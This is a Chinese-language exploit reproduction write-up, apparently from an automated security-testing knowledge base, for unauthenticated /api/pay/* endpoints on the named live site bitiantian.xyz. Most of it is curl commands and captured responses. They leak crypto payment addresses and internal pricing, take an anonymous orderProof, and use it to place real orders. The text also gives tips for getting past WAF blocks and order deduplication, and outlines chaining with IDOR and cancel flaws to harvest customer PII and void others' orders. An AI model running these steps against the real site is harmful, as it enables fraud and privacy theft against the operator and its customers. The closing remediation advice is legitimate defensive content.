# bitiantian.xyz /api/pay/* 零凭据支付配置泄露（orderProof / 链上收款地址 / 价格与代理折扣）

## 1. 前置条件
- 目标站点公网可达，**不需要任何账号、Cookie、Authorization、orderProof**（这是漏洞本体，不是前提）。
- 建议 `curl -sS -k --noproxy '*'` 直连。本类自研站经常在平台/本机代理链路上出现响应改写或流量不录制，容易误判成"接口不可达"。
- 如需放大验证建单，只需知道站点任意一个在售 `productId`（本实例 `chatgpt-plus`，直接从本接口的 `products[]` 里取，无需外部信息）。

## 2. 复现步骤

### 步骤 1（主判据）：完全匿名读支付配置
```bash
H='https://bitiantian.xyz'
curl -sS -k --noproxy '*' -w '\n[http=%{http_code} %{size_download}B]\n' \
  "$H/api/pay/config"
```

命中返回 200（本实例 6722B），响应体结构（两次独立验证合并：task#202 / task#211）：

```json
{
  "orderProof": "ord-<32位hex>",
  "agent": { "mode": "application", "free": true, "open": true, "isAgent": false, "state": "normal" },
  "channels": [
    { "id": "bsc",     "name": "BNB Chain USDT", "kind": "onchain", "enabled": true, "percentFee": 0, "fixedFee": 0, "note": "免手续费" },
    { "id": "polygon", "name": "Polygon USDT",   "kind": "onchain", "enabled": true, "percentFee": 0, "fixedFee": 0, "note": "免手续费" }
  ],
  "onchainNetworks": {
    "bsc": {
      "id": "bsc", "name": "BNB Chain", "symbol": "USDT",
      "address": "0x835c40aba99ceddf4f17cc78593e21e5c94f4ba0",
      "tokenAddress": "0x55d398326f99059fF775485246999027B3197955",
      "qr": "/images/pay-bsc.png", "configured": true
    },
    "polygon": {
      "id": "polygon", "name": "Polygon", "symbol": "USDT",
      "address": "0x835c40aba99ceddf4f17cc78593e21e5c94f4ba0",
      "tokenAddress": "0xc2132D05D31c914a87C6611C10748AEb04B58e8F",
      "qr": "/images/pay-polygon.png", "configured": true
    }
  },
  "products": [
    { "id": "chatgpt-plus",    "retailCny": 125,  "agentCny": 120, "stockPolicy": "stocked", "restockSlaMinutes": 20, "fulfillment": "cdkey" },
    { "id": "chatgpt-pro-5x",  "retailCny": 680,  "agentCny": 650, "stockPolicy": "stocked", "restockSlaMinutes": 20 },
    { "id": "chatgpt-pro-20x", "retailCny": 1150, "agentCny": 1120, "stockPolicy": "stocked", "restockSlaMinutes": 20 }
  ],
  "serviceDefaults": { "bluev": "bluev-premium", "ai-member": "chatgpt-plus", "api-recharge": "api-credit-10", "agent": "agent-membership" },
  "orderTtlMinutes": 15,
  "methods": [
    { "id": "bsc",     "ready": true, "note": "免手续费", "enabled": true, "percentFee": 0, "fixedFee": 0 },
    { "id": "polygon", "ready": true, "note": "免手续费", "enabled": true, "percentFee": 0, "fixedFee": 0 }
  ],
  "fiatMethods": [],
  "payModes": [ { "id": "onchain", "name": "链上 USDT", "desc": "BNB Chain / Polygon，链上自动核验" } ]
}
```

> 字段名说明：`percentFee` 为实测原字段（早期转录曾被敏感词替换成乱码串），排查看不到该键时按 `fee`/`rate` 近似字段找。

泄露内容分五类：
1. **下单凭证 `orderProof`** —— 建单接口的"防重放"值（52 字符，`ord-` + 48 位 hex），匿名可取、每次刷新轮换；
2. **链上收款基础设施** —— 两条链（BSC / Polygon）**同一个收款地址** `0x835c40ab…4ba0`，以及各自的 USDT 合约地址（BSC-USDT `0x55d398…7955`、Polygon-USDT `0xc2132D05…e8F`），`configured: true` 表示已启用；
3. **渠道与费率** —— `channels[]` 与 `methods[]` 双份下发，`percentFee=0`、`fixedFee=0`；
4. **内部定价策略** —— 每件商品 `retailCny` 与代理折扣价 `agentCny`，三档价差恒定（125/120、680/650、1150/1120，即每档 5/30/30 元空间），以及代理业务开关 `agent.open/free/mode`；
5. **运营参数** —— `orderTtlMinutes=15`（建单后付款窗口）、`stockPolicy=stocked`、`restockSlaMinutes=20`（补货 SLA）、`serviceDefaults`（服务→默认商品映射）、`fiatMethods=[]`（法币通道已关闭，只剩链上）。

### 步骤 1b（同族四接口，一并确认整族无鉴权）
```bash
for p in health catalog agent-config content; do
  curl -sS -k --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}B\n" "$H/api/pay/$p"
done
```
本实例全部 200，参考体量：`health` 103B、`catalog` 4098B、`agent-config` 298B、`content` 5450B。

- `GET /api/pay/health` → `{"ok":true,"mode":"onchain-monitor","time":"<ISO8601>","onchainReady":["bsc","polygon"]}`：泄露链上监控进程在跑、监控哪几条链（内部运行态）。
- `GET /api/pay/catalog` → 商品目录，每项同时带 `myPriceCny` / `myPriceType` / `agentCny`（游客态 myPriceType=retail），是 config 的价格副本，可互为对照。
- `GET /api/pay/agent-config` → 代理申请页的完整资格模型：
  ```json
  {"mode":"application","free":true,"open":true,"isAgent":false,"loggedIn":false,
   "application":{"state":"guest","lastResult":null,"submittedAt":null,"reviewedAt":null},
   "eligibility":{"requiredCompletedOrders":2,"validCompletedOrderCount":0,"progressCompletedOrders":0,"canApply":false},
   "products":[]}
  ```
  即：游客态也能读到"代理门槛 = 2 笔已完成订单"，`products:[]` 是未登录时不给代理价清单。
- `GET /api/pay/content` → 运营文案模块数组（`modules[].key/name/title/body/visible/sort`），含下单须知、账号条件、购买流程等原文。

### 步骤 2（判 `orderProof` 是不是访问控制）：连打两次
```bash
curl -sS -k --noproxy '*' "$H/api/pay/config" | grep -o '"orderProof":"[^"]*"'
curl -sS -k --noproxy '*' "$H/api/pay/config" | grep -o '"orderProof":"[^"]*"'
```
两次独立任务实测值均不同（task#202：`ord-8d376e96…` → `ord-f2716fa9…`；task#211：`ord-669d0479…`），且都不需要登录 ⇒ 它不是会话凭据，只是每次页面渲染下发的防重放标记。

### 步骤 3（放大验证）：拿匿名 orderProof 直接建单
```bash
curl -sS -k --noproxy '*' -X POST "$H/api/pay/orders" \
  -H 'content-type: application/json' \
  -d '{"productId":"chatgpt-plus","quantity":1,"method":"bsc",
       "contact":"probe@example.com","orderProof":"<步骤1/2 的 orderProof>"}' \
  -w '\n[http=%{http_code}]\n'
```
命中返回 200 + `{"order":{"id":"BTT<12位大写字母数字>","userId":null,...}}`。task#202 用同一手法连续建成三笔真实订单（`BTTMWBYM94Y9E031D` / `BTTMWBYTU3ZE149A8` / `BTTMWBYU95MB8F6AC`），全程无登录、无频控。

### 步骤 4（可选，阴性对照）：确认不是前端静态兜底
- 换一个不存在的路径 `GET /api/pay/configx`（或 `/api/pay/config/`）应 404，证明命中是精确路由而不是 SPA 通配兜底；
- 若响应里的 `products[]` 值与前端 bundle 里硬编码的演示数据逐字一致、且 `onchainNetworks` 全为 `configured:false`，则属前端静态价目表泄露，定级要降，不能按"实时业务配置"算。

## 3. 判据（同时成立才报）
1. 不带任何身份头 `GET /api/pay/config` → **HTTP 200**，且 body 同时含 `orderProof`（或同义的建单凭证字段）、`onchainNetworks` 的真实收款地址/合约地址、`products[].retailCny` 与 `agentCny`；
2. 连续两次请求 `orderProof` **发生变化**，且两次均无需登录 ⇒ 该字段不绑定会话/IP，不能承担访问控制；
3. 用匿名取得的 `orderProof` 调用建单接口被**接受**（200 + 真实订单号），证明凭证公开直接转化为"无门槛建单能力"；
4. （加分）`products[]` 中的 `agentCny` 低于 `retailCny` 且与前端可见售价不同 ⇒ 泄露的是内部代理折扣策略，而非公开价目表；
5. （加分）`/api/pay/health`、`/catalog`、`/agent-config`、`/content` 同为 200 ⇒ 是整族配置面缺鉴权，不是单点漏配，报告可整体定级。

## 4. 常见失败原因 / 误判排除
- **404 / 405**：路由改名或该版本把配置做成静态 JSON（转去打 `/config.json`、`/api/config` 这类静态件）；也可能是 API 前缀不同（`/api/v1/pay/config`）。
- **401 / 403**：目标已给该接口加鉴权，或前置 WAF 拦截；先做一条无障碍基线（如 `GET /api/pay/configx` 的 404 形态）判断是不是整体被墙，再换直连 / 换 UA 复测。注意本族**分端点加固**很常见——`config` 被拦但 `catalog`/`health` 仍 200，逐个打不要因一个 403 就放弃整族。
- **200 但只有 `products` 没有 `orderProof`**：说明建单凭证改由其它接口下发（常见 `/api/pay/challenge`、`/api/csrf`），沿建单接口的必填字段反查来源；此时本条只算价格/基础设施泄露。
- **走代理后 200 变 000/403、或平台流量里查不到本次请求**：本类站点对代理链路的 TLS/边缘行为不稳定，优先 `--noproxy '*'` 直连；**"没被流量代理录制"不等于接口不存在**。（注：本实例 task#211 经平台代理出口亦能拿到 200/6722B，两种信道都可先试。）
- **建单 400/403（提示 orderProof 无效）**：orderProof 可能带短 TTL（本实例 `orderTtlMinutes=15` 是订单付款窗口，凭证本身更短），或与 `productId`/`method` 绑定 —— 用刚拿到的值、同一 `productId` 在同一轮里完成建单，不要跨轮复用旧值。
- **订单号返回 409/重复**：个别实现会按 contact + 商品去重，换 `contact` 邮箱重试即可。
- **`fiatMethods` 为空**：本实例只开了链上通道，别把"没有支付宝/微信选项"误判成接口残缺。

## 5. 影响与放大面
- **支付基础设施外泄**：同一收款地址覆盖 BSC 与 Polygon 两条链、USDT 合约地址明确，可直接构造"看起来合法"的付款指引，对钓鱼/社工与伪造入金链路都是现成素材；同时暴露"该地址是平台自有热钱包"这一事实，链上资金流向可从该地址反向追踪订单规模。
- **内部定价策略外泄**：三档 `retailCny` 与 `agentCny` 的价差（5/30/30 元）直接暴露代理分成空间与最低拿货价，竞品价格战与代理挖角可利用；`agent.open/free/mode` + `eligibility.requiredCompletedOrders=2` 泄露代理业务的开放状态与准入门槛，可被用于批量养号刷代理资格。
- **运营参数外泄**：`orderTtlMinutes=15`、`stockPolicy=stocked`、`restockSlaMinutes=20` 让攻击者准确掌握建单后付款窗口与补货节奏，便于卡点（例如只在 stocked 时批量建单占库存，或利用 15 分钟窗口做订单状态竞态）。
- **防自动化失效（本条真正值钱的部分）**：`orderProof` 匿名可取且不绑定会话 ⇒ 下单接口的"凭证门槛"形同虚设，可脚本化无限建单。本实例据此连续建成三笔真实订单，订单号共享时间前缀 `BTTMWBY`，为后续订单域验证提供可控入口：
  - 建单后即可拿到自己的订单号，再打 `GET /api/pay/orders/{订单号}` —— 该站同接口存在零凭据 BOLA/IDOR（读他人订单邮箱、金额、内部通知邮箱），见 **kb#27536 / code `bitiantian-pay-orders-orderid-zeroauth-bola-order-detail`**；
  - `POST /api/pay/orders/{订单号}/cancel` 同样零鉴权零归属校验，匿名空 body 即可把任意订单 payment 置 void，见 **kb#27585**；
  - 三者串联即「匿名取凭证 → 建单 → 读全量 PII → 匿名取消」完整零鉴权链路（本条为入口环节）；
  - 批量建单 + 订单号前缀枚举 ⇒ 客户邮箱与消费记录批量导出面。
- **同一 `/api/pay/*` 命名空间应一并检查**：`config`、`catalog`、`agent-config`、`content`、`health`、`orders`（POST/GET/cancel）、支付回调与状态查询是否统一缺少会话绑定 —— 本目标已确认建单 `userId=null`（订单不归属账号），属同一鉴权模型缺陷。

## 6. 修复建议（供报告引用）
- `/api/pay/config` 对匿名请求只下发"渲染收银台所必需"的最小字段（如 `products[].retailCny`），剥离 `agentCny`、`agent.*`、`channels[].percentFee/fixedFee` 与完整 `onchainNetworks`（收款地址改为建单后按单下发）；
- `orderProof` 必须与一次性会话/订单草稿绑定、单次消费即失效，并配合服务端频控与风控；
- `/api/pay/health` 撤到内网或加管理鉴权（运行态不应公网匿名可读）；`/api/pay/agent-config` 未登录时只返回 `open:true/false`，不要回吐 `eligibility` 明细；
- 价格与折扣在服务端计价，前端只做展示，避免代理价随配置接口外流。

## 7. 验证记录（时间线）
| 任务 | finding | 时间(UTC) | 观测 |
|---|---|---|---|
| task#202 | 1907 | 2026-11-11 | `/api/pay/config` 200；orderProof 两次不同；匿名 orderProof 连建 3 单（BTTMWBYM94Y9E031D 等，userId=null） |
| task#211 | 2097 | 2026-11-11 15:17–16:05 | `/api/pay/config` 200/6722B（orderProof=ord-669d0479…，52 字符；三档价 125/120、680/650、1150/1120；orderTtlMinutes=15；stockPolicy=stocked/restockSlaMinutes=20）；`/health` 200/103B；`/catalog` 200/4098B；`/agent-config` 200/298B（requiredCompletedOrders=2）；`/content` 200/5450B |

落盘证据：`/root/artex/data/tasks/211/i83681/resp_13_pay_config.*`、`resp_14_pay_health.*`、`resp_15_pay_catalog.*`、`resp_16_pay_agent_config.*`、`resp_17_pay_content.*`（各含 .body/.hdr/.meta）。